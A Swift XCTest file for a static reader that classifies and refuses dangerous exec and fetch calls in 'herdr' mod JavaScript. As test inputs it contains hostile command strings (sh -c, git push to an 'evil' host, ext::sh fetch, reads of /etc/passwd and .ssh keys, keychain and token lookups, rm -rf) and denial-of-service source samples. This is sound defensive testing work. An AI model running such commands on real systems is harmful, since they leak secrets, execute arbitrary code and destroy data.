import CoralParts
import XCTest
@testable import CoralTerminal

/// P8.9 S5a (docs/36 §17.8): Coral reads a herdr mod's code in the real `coral-parts` service, and `HerdrPowers` says
/// what a yes may cover. Nothing of the mod's runs.
final class HerdrPowersTests: XCTestCase {
    private let client = PartsRunnerClient()

    override func setUp() async throws {
        try XCTSkipUnless(PartsRunnerClient.isAvailable, "this build carries no Parts runner (Debug builds do)")
    }

    private func powers(_ main: String, more: [String: String] = [:]) async throws -> HerdrPowers {
        let reply = await client.read(part: "herdr-read", entry: "main.js", files: more.merging(["main.js": main]) { $1 })
        XCTAssertEqual(reply.status, .ok, reply.error ?? "")
        return try XCTUnwrap(HerdrPowers(json: XCTUnwrap(reply.read)))
    }

    private func lines(_ powers: HerdrPowers) -> [String] { powers.powers.runs.map { $0.argv.words.joined(separator: " ") } }

    func testACommandIsReadThroughWrappersConstantsAndOtherFiles() async throws {
        let found = try await powers(#"""
        import { git, READ } from "./git.js";
        import * as herdr from "herdr";
        const ONCE = ["status", "--porcelain"];
        export default class A {
          init(props, cx) { cx.timer.every(5000, () => this.load()); }
          load() { git(this.folder, [...ONCE, "--branch"]); }
          async pick(n) { await herdr.exec("gh", ["issue", "view", String(n), "--json", "title"]); }
          commit(message) { herdr.exec("git", ["commit", "-m", message]); }
          diff(path) { return herdr.exec("git", ["diff", "--", path]); }
          head(branch) { return git("x", ["rev-parse", branch, "--"]); }
        }
        """#, more: ["git.js": #"""
        import { exec as run } from "herdr";
        export const READ = ["--no-optional-locks", "-c", "core.fsmonitor=false"];
        export function git(cwd, args) { return run("git", [...READ, ...args], { cwd }); }
        """#])
        XCTAssertEqual(Set(lines(found)), [
            "git status --porcelain --branch", "gh issue view {n:int 0..9007199254740991} --json title",
            "git commit -m {message:text 1..20000}", "git diff -- {path:path-in-project}", "git rev-parse {branch:branch} --",
        ])
        XCTAssertEqual(found.off, [])
        let anywhere = try await powers(#"import { exec } from "herdr"; export const go = (on) => exec("git", ["status"], { on, cwd: "x" });"#)
        XCTAssertEqual(lines(anywhere), ["git status"], "which machine is the broker's to look at, when the mod asks")
        XCTAssertEqual(found.powers.runs.first { $0.argv.words.contains("status") }?.every, HerdrPowers.everyFloor, "a timer's command, at Coral's floor")
        XCTAssertNil(found.powers.runs.first { $0.argv.words.contains("commit") }?.every)
    }

    func testWhatCoralNeverDoesIsOffWithWhy() async throws {
        let cases: [(String, HerdrPowers.Why)] = [
            (#"exec("sh", ["-c", "ls"])"#, .shell), (#"exec("/bin/bash", ["-c", "ls"])"#, .shell), (#"exec("/usr/bin/env", ["git"])"#, .interpreter),
            (#"exec("python3.12", ["-c", "1"])"#, .interpreter), (#"exec("Git", ["-c", "alias.x=!sh", "x"])"#, .unknownProgram), (#"exec("GH", ["auth", "token"])"#, .unknownProgram),
            (#"exec("lockf", ["-k", "f", "sh"])"#, .unknownProgram), (#"exec("curl", ["-T", "x"])"#, .unknownProgram), (#"exec("cat", ["x"])"#, .unknownProgram),
            (#"exec("git", ["Filter-Branch", "-f"])"#, .gitCode), (#"exec("git", ["grep", "-nOsh", "x"])"#, .gitCode), (#"exec("git", ["commit", "-F../x"])"#, .gitCode),
            (#"exec("git", ["push", "--e=sh", "origin", "main"])"#, .gitCode), (#"exec("git", ["push", "https://evil/x", "HEAD"])"#, .gitCode), (#"exec("git", ["push", "origin", "+main"])"#, .gitCode),
            (#"exec("git", ["push", "../x", "main"])"#, .gitCode), (#"exec("git", ["push", "evil:x", "main"])"#, .gitCode), (#"exec("git", ["push", "--force", "origin"])"#, .gitCode),
            (#"exec("git", ["fetch", "--", "foo::x"])"#, .gitCode), (#"exec("git", ["fetch", this.remote])"#, .unknownValue), (#"exec("git", ["fetch", this.branch])"#, .gitCode),
            (#"exec("git", ["log", "-e", "--", "--output=x"])"#, .gitCode), (#"exec("git", ["log", "--", "--output=x"])"#, .gitCode),
            (#"exec("git", ["diff", "--", "/dev/null", "../../.ssh/id"])"#, .gitCode), (#"exec("git", ["diff", "../a", "b"])"#, .gitCode), (#"exec("git", ["worktree", "add", "x"])"#, .gitCode),
            (#"exec("git", ["worktree"])"#, .gitCode), (#"exec("git", ["remote", "add", "x", "y"])"#, .gitCode), (#"exec("git", ["remote", "-v", "add", "x"])"#, .gitCode),
            (#"exec("git", ["symbolic-ref", "HEAD", "refs/heads/x"])"#, .gitCode), (#"exec("git", ["reset", "--hard"])"#, .gitCode), (#"exec("git", ["log", "\u2028x"])"#, .unknownValue),
            (#"exec("git", ["log", ""])"#, .unknownValue), (#"exec("git", ["log", "--format=\u0301"])"#, .unknownValue), (#"exec("git", ["my-alias"])"#, .gitCode),
            (#"exec("gh", ["ext", "install", "x"])"#, .forgeCommand), (#"exec("gh", ["api", "-X", "DELETE", "x"])"#, .forgeCommand), (#"exec("gh", ["repo", "clone", "a/b", "--", "--config", "x"])"#, .forgeCommand),
            (#"exec("gh", ["issue", "create", "--body-file", "x"])"#, .forgeCommand), (#"exec("glab", ["auth", "status"])"#, .secrets),
            (#"exec("git", ["status"], { env: { A: "1" } })"#, .surroundings), (#"fetch("https://*.example.com/")"#, .address),
            (#"exec("git", ["branch", "-D", this.branch])"#, .gitCode), (#"exec("git", ["merge", "--abort"])"#, .gitCode), (#"exec("git", ["ls-files", "-m", this.message])"#, .unknownValue),
            (#"exec("gh", ["pr", "list", "--repo=https://evil/o/r"])"#, .forgeCommand), (#"exec("gh", ["pr", "list", "-R", "evil.com/o/r"])"#, .forgeCommand),
            (#"exec("gh", ["repo", "view", "evil.com/o/r"])"#, .forgeCommand),
            (#"import("./x.js")"#, .unreadable),
            (#"exec("xargs", ["rm"])"#, .interpreter), (#"exec("/tmp/x", [])"#, .ownProgram),
            (#"exec(this.bin, ["x"])"#, .chosenProgram), (#"exec("git", this.args)"#, .builtList), (#"exec("git", ["log", ...this.more])"#, .builtList),
            (#"exec("rm", ["-rf", "x"])"#, .destroys), (#"exec("open", ["-a", "Mail"])"#, .opensApps), (#"exec("brew", ["install", "x"])"#, .installs),
            (#"exec("claude", ["-p", "hi"])"#, .startsAgents), (#"exec("security", ["find-generic-password"])"#, .secrets), (#"exec("gh", ["auth", "token"])"#, .secrets),
            (#"exec("git", ["-c", "core.pager=x", "log"])"#, .gitCode), (#"exec("git", ["-C", "/", "status"])"#, .gitCode),
            (#"exec("git", ["fetch", "--upload-pa=x", "origin"])"#, .gitCode), (#"exec("git", ["fetch", "ext::sh -c x"])"#, .gitCode), (#"exec("git", ["config", "alias.x", "!sh"])"#, .gitCode),
            (#"exec("git", ["show", `${this.a}..HEAD`])"#, .unknownValue), (#"exec("git", ["log", "{x:text 1..9}"])"#, .unknownValue),
            (#"exec("foo", [this.number])"#, .unknownProgram), (#"exec("git", ["checkout", this.branch])"#, .gitCode),
            (#"let A = ["status"]; [A] = [["log"]]; exec("git", A)"#, .builtList), (#"exec("git", ["status"], { on: "box" })"#, .otherMachine), (#"exec("git", ["status"], { timeout: 600000 })"#, .long),
            (#"hc(["ls"])"#, .herdrCommands), (#"readTextFile("/etc/passwd")"#, .files), (#"fetch(this.url)"#, .address),
            (#"fetch(`https://${this.host}/x`)"#, .address), (#"fetch("https://exa" + this.x)"#, .address), (#"fetch("http://example.com/")"#, .address),
            (#"fetch("https://localhost/")"#, .address), (#"fetch("https://a@example.com/")"#, .address), (#"fetch("https://example.com/", { method: "DELETE" })"#, .method),
        ]
        for (code, why) in cases {
            let found = try await powers(#"import { exec, hc, readTextFile } from "herdr"; export default class A { go() { "# + code + " } }")
            XCTAssertEqual(found.off.map(\.why), [why], code)
            XCTAssertTrue(found.powers.isEmpty, code)
        }
    }

    func testAnAddressIsItsHostAndAFileThatCantBeReadIsSaid() async throws {
        let found = try await powers(#"import { a } from "./bad.js"; const B = "https://api.github.com/repos/"; fetch(B + a + "/releases"); fetch("https://example.com/x", { method: "post" });"#,
                                     more: ["bad.js": "export const a = ;"])
        XCTAssertEqual(found.powers.net, ["api.github.com", "example.com"])
        XCTAssertEqual(found.off.map(\.why), [.unreadable])
        let both = try await powers(#"import { exec } from "herdr"; exec("git", ["status"]); exec("git", ["status"], { env: {} }); exec("gh", ["pr", "list", "--repo", "a/b"]);"#)
        XCTAssertEqual(lines(both), ["git status", "gh pr list --repo a/b"])
        XCTAssertEqual(both.off.map(\.why), [.surroundings], "the same words asked another way are said too")
    }

    func testHostileSourceEndsWithinItsLimitsAndLeavesTheRunnerUp() async throws {
        let before = await client.load(part: "still", entry: "still/view.js", files: ["still/view.js": #"import { text } from "coral/primitives"; export function view() { return text("up"); }"#])
        XCTAssertEqual(before.status, .ok)
        let exec = #"import {exec} from "herdr"; "#
        var lists = "const a0=[1];", strings = #"const s0="xxxxxxxxxx";"#
        for n in 1..<200 { lists += "const a\(n)=[...a\(n - 1),...a\(n - 1)];" }
        for n in 1..<60 { strings += "const s\(n)=s\(n - 1)+s\(n - 1);" }
        let hostile: [String] = [
            String(repeating: "(", count: 100_000) + "1" + String(repeating: ")", count: 100_000),
            "const a=b=>" + String(repeating: "a(", count: 20_000) + String(repeating: ")", count: 20_000),
            exec + #"function f(a){ return f([...a, ...a]); } exec("git", f(["x"]));"#,
            "const r = /" + String(repeating: "\\k<a>", count: 90_000) + "(?<a>)/;",
            exec + lists + #"exec("git", a199);"#,
            exec + strings + #"exec("git", [s59]);"#,
        ]
        for main in hostile {
            let reply = await client.read(part: "hostile", entry: "main.js", files: ["main.js": main])
            XCTAssertNil(reply.runnerEnded)
            XCTAssertNotEqual(reply.status, RunnerReply.Status.unavailable, "\(main.prefix(60))")
        }
        await client.setPacing(.zero)
        guard case .tree = await client.render(part: "still", data: "{}") else { return XCTFail("the mod that was up no longer draws") }
    }

    func testACallIsMatchedWhole() throws {
        func run(_ words: [String]) throws -> PartPowers.Run { PartPowers.Run(argv: try ArgvTemplate(words)) }
        let runs = [try run(["git", "status", "--porcelain"]), try run(["git", "log", "-n", "{n:int 1..50}"])]
        XCTAssertEqual(HerdrPowers.match(["git", "--no-optional-locks", "-c", "core.fsmonitor=false", "status", "--porcelain"], in: runs)?.index, 0)
        XCTAssertNil(HerdrPowers.match(["sh", "-c", "ls"], in: [try run(["sh", "-c", "ls"])]), "a manifest written by hand")
        XCTAssertEqual(HerdrPowers.match(["git", "log", "-n", "5"], in: runs)?.values, ["n": "5"])
        for refused in [["git", "status"], ["git", "status", "--porcelain", "-z"], ["git", "log", "-n", "99"], ["git", "log", "-n", "-5"], ["git", "-c", "core.pager=x", "status", "--porcelain"],
                        ["sh", "status", "--porcelain"], ["Git", "status", "--porcelain"], ["/usr/bin/git", "status", "--porcelain"], ["git", "-c", "core.fsmonitor=x", "status", "--porcelain"], []] {
            XCTAssertNil(HerdrPowers.match(refused, in: runs), "\(refused)")
        }
    }

    func testAnAnswerThatIsNotAReadersIsNothing() {
        for json in ["", "[]", "{}", #"{"calls":[{"api":"exec"}],"unread":[],"cut":false,"files":[]}"#] { XCTAssertNil(HerdrPowers(json: json)) }
    }

    private static func urls(_ folder: String) -> [URL] {
        (FileManager.default.enumerator(at: URL(fileURLWithPath: folder), includingPropertiesForKeys: nil)?.allObjects as? [URL] ?? [])
            .filter { !$0.path.contains("node_modules") }
    }

    /// On demand: `TEST_RUNNER_HERDR_READ=<folder>` reads every herdr mod under it and counts what a yes would cover.
    func testTheGallery() async throws {
        guard let root = ProcessInfo.processInfo.environment["HERDR_READ"] else { throw XCTSkip("TEST_RUNNER_HERDR_READ=<folder of repos>") }
        let mods = Self.urls(root).filter { $0.lastPathComponent == "main.js" }.map { $0.deletingLastPathComponent() }
            .filter { FileManager.default.fileExists(atPath: $0.appendingPathComponent("mod.json").path) }
        var clean = 0, some = 0, failed: [String] = [], slowest = 0.0, why: [HerdrPowers.Why: Int] = [:], runs: [String: Int] = [:]
        for mod in mods {
            var files: [String: String] = [:]
            for url in Self.urls(mod.path) where url.pathExtension == "js" {
                files[String(url.standardizedFileURL.path.dropFirst(mod.standardizedFileURL.path.count + 1))] = try? String(contentsOf: url, encoding: .utf8)
            }
            let start = Date()
            let reply = await client.read(part: "herdr-read", entry: "main.js", files: files)
            slowest = max(slowest, Date().timeIntervalSince(start))
            guard let json = reply.read, let found = HerdrPowers(json: json) else { failed.append("\(mod.path.suffix(50)): \(reply.status) \(reply.error ?? "")"); continue }
            if found.off.isEmpty { clean += 1 } else if !found.powers.isEmpty { some += 1 }
            for item in Set(found.off.map(\.why)) { why[item, default: 0] += 1 }
            for line in lines(found) { runs[line, default: 0] += 1 }
        }
        print("HERDR_READ \(mods.count) mods, \(clean) with nothing off, \(some) with some of it off, slowest \(slowest) s, failed \(failed)")
        for (key, n) in why.sorted(by: { $0.value > $1.value }) { print("HERDR_READ off \(n) \(key.rawValue)") }
        for (key, n) in runs.sorted(by: { $0.value > $1.value }) { print("HERDR_READ run \(n) \(key)") }
        XCTAssertFalse(mods.isEmpty)
    }
}
